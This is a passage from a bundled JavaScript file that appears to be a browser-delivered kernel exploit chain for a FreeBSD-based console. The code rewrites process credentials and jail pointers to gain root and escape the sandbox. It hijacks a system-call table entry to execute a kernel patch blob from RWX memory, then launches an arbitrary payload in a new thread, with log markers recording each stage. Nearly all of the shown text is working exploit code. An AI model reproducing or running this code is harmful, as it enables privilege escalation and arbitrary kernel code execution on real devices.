                    mark("JB-RESTORE", why + " rdir=" + (okRdir ? 1 : 0) + " jdir=" + (okJdir ? 1 : 0) + " prison=" + (okPr ? 1 : 0) + " uid=" + sc2(SYS.getuid).i32 + " -> " + (okAll ? "fdescfree/crfree are balanced again" : "NOT RESTORED -- reboot before closing the browser"));
                    check("JB-RESTORED-CLEAN", okAll, "rdir/jdir/prison readback");
                    jbRestored = okAll;
                    return okAll;
                  };
                  U.setInt32(CR_UID, 4919);
                  probeUid = sc2(SYS.getuid).i32 >>> 0;
                  mark("JB-UCRED-PROBE", "wrote cr_uid=0x1337 getuid=0x" + probeUid.toString(16) + " match=" + (probeUid === 4919 ? 1 : 0));
                  U.setInt32(CR_UID, 0);
                  U.setInt32(CR_RUID, 0);
                  U.setInt32(CR_SVUID, 0);
                  U.setInt32(CR_NGROUPS, 1);
                  U.setInt32(CR_RGID, 0);
                  U.setBInt(CR_PRISON, prison0);
                  U.setBInt(CR_SCECAPS1, NEG1);
                  U.setBInt(CR_SCECAPS0, NEG1);
                  F.setBInt(FD_RDIR, rootvn);
                  F.setBInt(FD_JDIR, rootvn);
                  mark("JB-CAPS-READBACK", "caps0=" + read82(jbUcred.add32(96)) + " caps1=" + read82(jbUcred.add32(104)) + " want=-1/-1");
                  uidNow2 = sc2(SYS.getuid).i32;
                  euNow = stGeteuid ? callAddr(stGeteuid, []).i32 : uidNow2;
                  suNow = stSetuid ? callAddr(stSetuid, [0]).i32 : 0;
                  rbUid = U.getInt32(CR_UID);
                  rbPrison = U.getBInt(CR_PRISON);
                  rbRdir = F.getBInt(FD_RDIR);
                  after2 = [];
                  escaped = false;
                  if (stOpen) for (_i57 = 0; _i57 < probePaths.length; _i57++) {
                    _pth = probePaths[_i57];
                    _pab = new ArrayBuffer(_pth.length + 1);
                    keepAlive2.push(_pab);
                    _pu = new Uint8Array(_pab);
                    for (_j1 = 0; _j1 < _pth.length; _j1++) _pu[_j1] = _pth.charCodeAt(_j1);
                    _fd0 = callAddr(stOpen, [bufAddr(_pab), 0, 0]).i32;
                    after2.push(_pth + "=" + _fd0);
                    if (_fd0 >= 0) {
                      sc2(SYS.close, _fd0);
                      if (before[_i57] && before[_i57].indexOf("=-") > 0) escaped = true;
                    }
                  }
                  jbDone = uidNow2 === 0 && rbUid === 0 && sameI64(rbPrison, prison0) && sameI64(rbRdir, rootvn);
                  jailbroken = jbDone;
                  mark("JB-ROOT", "getuid=" + uidNow2 + " geteuid=" + euNow + " setuid0=" + suNow + " cr_uid=" + rbUid + " cr_prison=" + rbPrison + " fd_rdir=" + rbRdir + " sandbox_after=[" + after2.join(" ") + "] escaped=" + (escaped ? 1 : 0));
                  check("JB-ROOT-AND-ESCAPE", jbDone, "getuid=" + uidNow2 + " cr_uid=" + rbUid);
                }
              }
              if (jbDone && DO_PATCH) {
                jitStub = findStub(533), kexecStub = findStub(661);
                mark("KPATCH-PRE", "sites=" + SITES.length + " jitStub=" + (jitStub ? 1 : 0) + " kexecStub=" + (kexecStub ? 1 : 0));
                if (check("kpatch-preconditions", !!kpatchBlob && SITES.length >= 4 && !!jitStub && !!kexecStub, "blob/sites/stubs missing")) {
                  if (jbUcred) {
                    write82(jbUcred.add32(96), NEG1);
                    write82(jbUcred.add32(104), NEG1);
                  }
                  mark("JIT-CRED", "caps1=" + (jbUcred ? read82(jbUcred.add32(104)) : "n/a") + " geteuid=" + (stGeteuid ? callAddr(stGeteuid, []).i32 : -1));
                  jitFd = callAddr(jitStub, [0, 16384, 7]).i32;
                  jitErr = jitFd < 0 ? errno() : 0;
                  KEXEC_MAP = new int64(537919488, 9);
                  mm = sc2(SYS.mmap, KEXEC_MAP, 16384, 7, 17, jitFd, 0);
                  mapAddr = new int64(mm.lo, mm.hi);
                  mapErr = mm.i32 === -1 ? errno() : 0;
                  mapOk = jitFd >= 0 && mm.i32 !== -1 && sameI64(mapAddr, KEXEC_MAP);
                  mark("KPATCH-MAP", "jitshm=" + jitFd + " jitErr=" + jitErr + " mmap=" + mapAddr + " mapErr=" + mapErr + " fixed=" + KEXEC_MAP);
                  if (check("kpatch-rwx-map", mapOk, "jitFd=" + jitFd + " jitErr=" + jitErr + " map=" + mapAddr)) {
                    for (_o6 = 0; _o6 < kpatchBlob.length; _o6 += 8) {
                      _lo = 0, _hi = 0;
                      for (_k19 = 0; _k19 < 4; _k19++) _lo |= (kpatchBlob[_o6 + _k19] || 0) << 8 * _k19;
                      for (_k20 = 0; _k20 < 4; _k20++) _hi |= (kpatchBlob[_o6 + 4 + _k20] || 0) << 8 * _k20;
                      p.write8(mapAddr.add32(_o6), new int64(_lo >>> 0, _hi >>> 0));
                    }
                    copied = true;
                    for (_o7 = 0; _o7 < kpatchBlob.length && copied; _o7++) if (p.read1(mapAddr.add32(_o7)) !== kpatchBlob[_o7]) copied = false;
                    mark("KPATCH-COPY", "bytes=" + kpatchBlob.length + " copied=" + (copied ? 1 : 0));
                    if (check("kpatch-blob-copied", copied, "")) {
                      sysent = KBASE.add32(off.k_sysent_661);
                      gadget = KBASE.add32(off.k_jmp_rsi);
                      SV = kview(sysent);
                      oNarg = SV.getInt32(0);
                      oCall = SV.getBInt(8);
                      oThr = SV.getInt32(44);
                      gb = read82(gadget);
                      gadgetOk = (gb.low & 65535) === 9983;
                      sitesOk = true;
                      _iterator14 = _createForOfIteratorHelper(SITES);
                      try {
                        for (_iterator14.s(); !(_step14 = _iterator14.n()).done;) {
                          _st = _step14.value;
                          _b2 = read82(KBASE.add32(_st)).low & 255;
                          if (!(_b2 >= 112 && _b2 <= 127 || _b2 === 235)) sitesOk = false;
                        }
                      } catch (err) {
                        _iterator14.e(err);
                      } finally {
                        _iterator14.f();
                      }
                      mark("SYSENT-SAVE", "narg=" + oNarg + " call=" + oCall + " thr=" + oThr + " gadget=" + gadget + "(ff26=" + (gadgetOk ? 1 : 0) + ") sitesOk=" + (sitesOk ? 1 : 0));
                      if (check("kpatch-arm-gates", gadgetOk && kptr(oCall) && sitesOk && oNarg >= 0 && oNarg <= 8, "gadget=" + (gadgetOk ? 1 : 0) + " oCall_kptr=" + (kptr(oCall) ? 1 : 0) + " sites=" + (sitesOk ? 1 : 0))) {
                        rc = -1;
                        try {
                          SV.setInt32(0, 2);
                          SV.setBInt(8, gadget);
                          SV.setInt32(44, 1);
                          armed = sameI64(SV.getBInt(8), gadget);
                          mark("SYSENT-ARMED", "sy_call=" + SV.getBInt(8) + " ok=" + (armed ? 1 : 0));
                          if (armed) rc = callAddr(kexecStub, [mapAddr]).i32;
                        } finally {
                          SV.setInt32(0, oNarg);
                          SV.setBInt(8, oCall);
                          SV.setInt32(44, oThr);
                        }
                        allEb = true;
                        _iterator15 = _createForOfIteratorHelper(SITES);
                        try {
                          for (_iterator15.s(); !(_step15 = _iterator15.n()).done;) {
                            st = _step15.value;
                            if ((read82(KBASE.add32(st)).low & 255) !== 235) allEb = false;
                          }
                        } catch (err) {
                          _iterator15.e(err);
                        } finally {
                          _iterator15.f();
                        }
                        restored = sameI64(SV.getBInt(8), oCall) && SV.getInt32(0) === oNarg && SV.getInt32(44) === oThr;
                        kpDone = rc === 0 && allEb && restored;
                        kpatched = kpDone;
                        mark("KEXEC", "syscall(661)=" + rc + " sites_eb=" + (allEb ? 1 : 0) + " sysent_restored=" + (restored ? 1 : 0));
                        check("KERNEL-PATCHED", kpDone, "rc=" + rc + " allEb=" + (allEb ? 1 : 0) + " restored=" + (restored ? 1 : 0));
                      }
                    }
                  }
                }
              }
              if (kpDone && DO_PAYLOAD && payloadBlob && payloadBlob[0] === 233) {
                sz = payloadBlob.length + 16383 & ~16383;
                m = sc2(SYS.mmap, 0, sz, 7, 4098, -1, 0);
                entry = new int64(m.lo, m.hi);
                mErr = m.i32 === -1 ? errno() : 0;
                entryOk = m.i32 !== -1 && entry.hi >>> 0 > 0;
                mark("PAYLOAD-MAP", "mmap(anon,rwx,0x" + sz.toString(16) + ")=" + entry + " err=" + mErr);
                if (check("payload-rwx-map", entryOk, "map=" + entry + " err=" + mErr)) {
                  for (_o8 = 0; _o8 < payloadBlob.length; _o8 += 8) {
                    _lo2 = 0, _hi2 = 0;
                    for (_k21 = 0; _k21 < 4; _k21++) _lo2 |= (payloadBlob[_o8 + _k21] || 0) << 8 * _k21;
                    for (_k22 = 0; _k22 < 4; _k22++) _hi2 |= (payloadBlob[_o8 + 4 + _k22] || 0) << 8 * _k22;
                    p.write8(entry.add32(_o8), new int64(_lo2 >>> 0, _hi2 >>> 0));
                  }
                  bad2 = -1;
                  for (_o9 = 0; _o9 < payloadBlob.length && bad2 < 0; _o9++) if (p.read1(entry.add32(_o9)) !== payloadBlob[_o9]) bad2 = _o9;
                  mark("PAYLOAD-COPY", "bytes=" + payloadBlob.length + (bad2 < 0 ? " ok" : " MISMATCH@0x" + bad2.toString(16)));
                  slot = webkitBase.add32(off.wk___imp_pthread_create);
                  fn = p.read8(slot);
                  expect = libkernelBase.add32(off.k_pthread_create);
                  mark("PTHREAD-RESOLVE", "got=" + fn + " expect=" + expect);
                  if (bad2 < 0 && check("pthread-got-matches", sameI64(fn, expect), "got=" + fn)) {
                    thr = new ArrayBuffer(8);
                    keepAlive2.push(thr);
                    new Uint8Array(thr).fill(0);
                    thrAddr = bufAddr(thr);
                    _rc = callAddr(expect, [thrAddr, 0, entry, 0]).i32;
                    tdv = new DataView(thr);
                    handle = new int64(tdv.getUint32(0, true), tdv.getUint32(4, true));
                    plDone = _rc === 0 && handle.hi >>> 0 > 0;
                    payloadRunning = plDone;
                    mark("PAYLOAD-RUN", "pthread_create=" + _rc + " handle=" + handle);
                    check("PAYLOAD-RUNNING", plDone, "rc=" + _rc + " handle=" + handle);
                  }
                }
              }
              try {
                TDU = CT1.add32(304);
                _before = read82(TDU);
                wasOk = sameI64(_before, UCRED);
                if (!wasOk) write82(TDU, UCRED);
                _after = read82(TDU);
                mark("JB-TDUCRED", "w1.td_ucred=" + _before + " want=" + UCRED + " passB_restore_was_exact=" + (wasOk ? 1 : 0) + " repaired=" + (wasOk ? 0 : 1) + " now=" + _after);
                check("JB-TDUCRED-CLEAN", sameI64(_after, UCRED), "w1.td_ucred must equal the real ucred before this thread is torn down at process exit (crfree runs on it)");
              } catch (e6) {
                mark("JB-TDUCRED-THREW", e6 && e6.message || String(e6));
              }
              if (jbRestoreHook && !KEEP_JB) jbRestoreHook("end-of-run");else if (jbRestoreHook) {
                mark("JB-KEEP", "?keepjb=1 -- jailbreak left LIVE. The handles will be restored on pagehide; if the browser is killed instead, REBOOT rather than closing it.");
                window.addEventListener("pagehide", function () {
                  try {
                    jbRestoreHook("pagehide");
                  } catch (e) {}
                });
              }
              mark("EG-VERDICT", "fw=" + fwKey + " kernel_base=" + KBASE + " jailbroken=" + (jbDone ? 1 : 0) + " kpatched=" + (kpDone ? 1 : 0) + " payload_running=" + (plDone ? 1 : 0) + " armings=" + armCount + " jb_restored=" + (jbRestored ? 1 : 0) + "  (.data/.text/caps need a reboot; the refcounted handles do not)");
              allDone = true;
            case 187:
              capsBack = CAPS_RESTORE && capsWrote > 0 ? 256 - capsWrote & 255 : 0;
              mf3 = multiFire([{
                kind: "sweep",
                step: O_RAN,
                probe: OID.add32(81),
                low: 16777215
              }, {
                kind: "dec",
                addr: CAPS_B,
                n: capsBack
              }], "oid+0x54+caps-restore");
              if (!(mf3 === null)) {
                _context0.n = 188;
                break;
              }
              return _context0.a(2);
            case 188:
              ran2 = mf3[0];
              mark("KF-RAN", "oid+0x54=" + (ran2.b < 0 ? "NO-MATCH" : "0x" + ran2.b.toString(16)) + " cands=" + ran2.n + " want=0x1");
              check("KF-UNHIDE-LANDED", ran2.b === 1 && ran2.n === 1, "oid+0x54=" + ran2.b + " (1 => sysctl_root passed the visibility check, so the .data write at kern.file oid+0x50 landed)");
              xfData = null, xfFile = null, kfSeen = 0;
              if (!(got && got.rv === 0 && got.len >= 80)) {
                _context0.n = 195;
                break;
              }
              n = Math.min(got.len, KF_BYTES) / 80 | 0;
              _i58 = 0;
            case 189:
              if (!(_i58 < n)) {
                _context0.n = 194;
                break;
              }
              _o0 = _i58 * 80;
              kfSeen++;
              if (!(kfDv.getUint32(_o0 + 0, true) !== 80)) {
                _context0.n = 190;
                break;
              }
              return _context0.a(3, 193);
            case 190:
              if (!(kfDv.getInt32(_o0 + 8, true) !== pid)) {
                _context0.n = 191;
                break;
              }
              return _context0.a(3, 193);
            case 191:
              if (!(kfDv.getInt32(_o0 + 16, true) !== kfSock)) {
                _context0.n = 192;
                break;
              }
              return _context0.a(3, 193);
            case 192:
              xfFile = new int64(kfDv.getUint32(_o0 + 24, true), kfDv.getUint32(_o0 + 28, true));
              xfData = new int64(kfDv.getUint32(_o0 + 56, true), kfDv.getUint32(_o0 + 60, true));
              return _context0.a(3, 194);
            case 193:
              _i58++;
              _context0.n = 189;
              break;
            case 194:
              mark("KF-SCAN", "entries=" + n + " seen=" + kfSeen + " pid=" + pid + " fd=" + kfSock + " xf_file=" + xfFile + " xf_data=" + xfData);
              check("KF-SOCKET-NAMED", !!xfData, "xf_data=" + xfData);
              _context0.n = 196;
              break;
            case 195:
              mark("KF-SCAN", "skipped rv=" + after.rv + " errno=" + after.err + " reason=caps_gate_still_closed_as_predicted");
            case 196:
              mark("KF-VERDICT", "fw=" + fwKey + " kernel_base=" + KBASE + " anchor_confirmed=" + (on.v === KERN_FILE_NUM ? 1 : 0) + " unhide_landed=" + (ran2.b === 1 ? 1 : 0) + " sysctl_rv=" + after.rv + " errno=" + after.err + " xf_data=" + (xfData ? xfData : "none") + " armings=" + armCount + " next=set_cr_sceCaps_bit62_ucred+0x64_bit30");
              mark("KF-DATA-LEFT-DIRTY", "oid+0x50 left nonzero and oid+0x51..0x54 perturbed by the sweep -- .data is reloaded from the boot image, so REBOOT clears it. No restore attempted on purpose.");
              nodes = 256 + capsWrote + (CAPS_RESTORE && capsWrote > 0 ? 256 - capsWrote : 0);
              mark("CAPS-COLLATERAL", "caps67_nodes=" + nodes + " caps1_lo24_delta=-" + (nodes >> 8) + " exact=" + ((nodes & 255) === 0 ? 1 : 0) + " bits24_63=untouched kind=bitmask_not_pointer reboot=restores");
              allDone = true;
              reapNow("final a=" + armCount);
              setNode0(0, N0SINK);
              renew = 0;
              for (_i59 = 0, _POOL = POOL; _i59 < _POOL.length; _i59++) {
                _fd1 = _POOL[_i59];
                if (sc2(SYS.setsockopt, _fd1, IPPROTO_IPV62, IPV6_RTHDR2, pAd, RTH_SIZE).i32 === 0) renew++;
              }
              mark("PR-NEUTRALISE", "next=0 on " + renew + "/" + POOL.length + "  armings_left_dangling=" + armCount + "  (workers deliberately NOT terminated: their td_proc is corrupt and terminate() would make them syscall)");
              drWbAb = new ArrayBuffer(NBLOCK * 64);
              keepAlive2.push(drWbAb);
              drStAb = new ArrayBuffer(NBLOCK * 4);
              keepAlive2.push(drStAb);
              drStDv = new DataView(drStAb);
              drStAd = bufAddr(drStAb);
              drBidAd = bufAddr(bidAb);
              drGate = true;
              drGateSt = "";
              drGatePoll = sc2(SYS.aio_multi_poll, idAd2, NUM2, stAd2).i32;
              for (_k23 = 0; _k23 < NUM2; _k23++) {
                _st2 = stDv2.getUint32(_k23 * 4, true) >>> 0;
                drGateSt += (_k23 ? "," : "") + _st2.toString(16);
                if ((_st2 & 65535) < 3 && (_st2 & 2147483648) === 0) drGate = false;
              }
              mark("PR-GATE", "poll=" + drGatePoll + " ok=" + (drGate ? 1 : 0) + " st=[" + drGateSt + "] rule=every_race_id_terminal_or_gone");
              if (drGate) {
                _context0.n = 197;
                break;
              }
              mark("PR-DRAIN-SKIPPED", "a race request is still live -- workers NOT released");
              _context0.n = 201;
              break;
            case 197:
              drWr = sc2(SYS.write, bsp1, bufAddr(drWbAb), NBLOCK * 64).i32;
              drSpins = 0;
              drDone = 0;
            case 198:
              if (!(drSpins < 200)) {
                _context0.n = 200;
                break;
              }
              sc2(SYS.aio_multi_poll, drBidAd, NBLOCK, drStAd);
              drDone = 0;
              for (_k24 = 0; _k24 < NBLOCK; _k24++) if ((drStDv.getUint32(_k24 * 4, true) & 65535) >= 3) drDone++;
              if (!(drDone === NBLOCK)) {
                _context0.n = 199;
                break;
              }
              return _context0.a(3, 200);
            case 199:
              drSpins++;
              _context0.n = 198;
              break;
            case 200:
              drSt = "";
              for (_k25 = 0; _k25 < NBLOCK; _k25++) drSt += (_k25 ? "," : "") + (drStDv.getUint32(_k25 * 4, true) >>> 0).toString(16);
              drDel = sc2(SYS.aio_multi_delete, drBidAd, NBLOCK, drStAd).i32;
              mark("PR-DRAIN", "wr=" + drWr + " done=" + drDone + "/" + NBLOCK + " spins=" + drSpins + " st=[" + drSt + "] del=" + drDel);
            case 201:
              _context0.n = 203;
              break;
            case 202:
              _context0.p = 202;
              _t28 = _context0.v;
              mark("THREW", _t28 && _t28.message ? _t28.message : String(_t28));
              state("threw", "bad");
              try {
                notify("Erreur", "La chaine a leve une exception. Rien de plus ne sera tente.", "bad", 9e3);
              } catch (eR) {}
            case 203:
              _context0.p = 203;
              try {
                if (jbRestoreHook) jbRestoreHook("finally");
              } catch (e5) {
                mark("JB-RESTORE-THREW", e5 && e5.message || String(e5));
              }
              try {
                if (opened.length && closeFd && mainArmed) {
                  _n2 = 0;
                  _iterator16 = _createForOfIteratorHelper(opened);
                  try {
                    for (_iterator16.s(); !(_step16 = _iterator16.n()).done;) {
                      _fd10 = _step16.value;
                      if (closeFd(_fd10) === 0) _n2++;
                    }
                  } catch (err) {
                    _iterator16.e(err);
                  } finally {
                    _iterator16.f();
                  }
                  mark("STRAGGLERS-CLOSED", _n2 + "/" + opened.length);
                }
              } catch (e3) {
                mark("CLOSE-THREW", e3 && e3.message || String(e3));
              }
              try {
                if (pinRestore) pinRestore();
              } catch (e4) {
                mark("PIN-RESTORE-THREW", e4 && e4.message || String(e4));
              }
              try {
                if (mainArmed && mainMf && mainOrig && p) {
                  p.write8(mainMf, mainOrig);
                  mainArmed = false;
                  mark("EXPM1-RESTORED", "expm1(1)=" + Math.expm1(1));
                }
              } catch (e2) {
                mark("DISARM-THREW", e2 && e2.message || String(e2));
              }
              try {
                if (typeof A !== "undefined" && A) A.busy = 0;
              } catch (e) {}
              try {} catch (eA) {}
              if (!refused) {
                mark("PROOF-SUMMARY-FINAL", "pass=" + passCount + " fail=" + failCount + (allDone ? "" : "  INCOMPLETE"));
              }
              try {
                if (!refused) finishUI(payloadRunning);
              } catch (eUI) {}
              return _context0.f(203);
            case 204:
              return _context0.a(2);
          }
        }, _callee0, null, [[180, 184], [168, 172], [103, 108, 109, 110], [74, 80], [71, 83], [63, 68], [54, 56], [52, 61], [47, 50], [12,, 14, 15], [1, 202, 203, 204]]);
      }))();
    }
  });
  var require_entry = __commonJS({
    "entry.js": function entryJs() {
      var import_promise = __toESM(require_promise());
      var import_finally = __toESM(require_finally());
      var import_assign = __toESM(require_assign());
      var import_entries = __toESM(require_entries());
      var import_values = __toESM(require_values());
      var import_from = __toESM(require_from());
      var import_includes = __toESM(require_includes());
      var import_find = __toESM(require_find());
      var import_find_index = __toESM(require_find_index());
      var import_flat = __toESM(require_flat());
      var import_pad_start = __toESM(require_pad_start());
      var import_pad_end = __toESM(require_pad_end());
      var import_includes2 = __toESM(require_includes2());
      var import_starts_with = __toESM(require_starts_with());
      var import_ends_with = __toESM(require_ends_with());
      var import_repeat = __toESM(require_repeat());
      var import_map = __toESM(require_map());
      var import_set = __toESM(require_set());
      var import_weak_map = __toESM(require_weak_map());
      var import_weak_set = __toESM(require_weak_set());
      var import_is_nan = __toESM(require_is_nan());
      var import_is_integer = __toESM(require_is_integer());
      var import_is_finite = __toESM(require_is_finite());
      var import_parse_int = __toESM(require_parse_int());
      var import_trunc = __toESM(require_trunc());
      var import_url_search_params = __toESM(require_url_search_params());
      var import_dom_collections = __toESM(require_dom_collections());
      var import_runtime = __toESM(require_runtime());
      init_fetch();
      var import_jb = __toESM(require_jb());
      (function () {
        if (typeof globalThis === "undefined") {
          try {
            window.globalThis = window;
          } catch (e) {}
        }
      })();
    }
  });
  require_entry();
})();
